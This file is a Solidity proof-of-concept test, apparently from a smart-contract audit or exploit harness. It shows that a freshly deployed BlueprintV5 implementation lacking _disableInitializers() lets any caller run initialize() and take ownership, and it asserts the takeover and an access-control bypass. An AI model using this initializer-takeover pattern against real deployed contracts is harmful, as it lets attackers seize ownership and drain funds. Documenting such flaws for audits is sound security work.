// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../../src/BlueprintV5.sol";

contract Exploit_230_L11_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);

        // The harness proxy is already initialized (reinitializer(5) consumed), so the
        // front-run of initialize() on it is impossible. Closest realistic variant:
        // the BlueprintV5 implementation itself is deployed without _disableInitializers(),
        // so anyone can call initialize() on a freshly deployed instance and seize ownership.
        BlueprintV5 fresh = new BlueprintV5();

        vm.prank(attacker);
        (bool ok, ) = address(fresh).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "initialize on fresh implementation failed");

        (bool s, bytes memory d) = address(fresh).staticcall(abi.encodeWithSignature("owner()"));
        assertTrue(s, "owner call failed");
        assertEq(abi.decode(d, (address)), attacker, "attacker did not become owner");

        // Also record the access-control bypass probe on a second fresh instance.
        BlueprintV5 fresh2 = new BlueprintV5();
        bool bypassed = _bypass("initialize", address(fresh2), abi.encodeWithSignature("initialize()"));
        assertTrue(bypassed, "initialize bypass failed");
    }
}
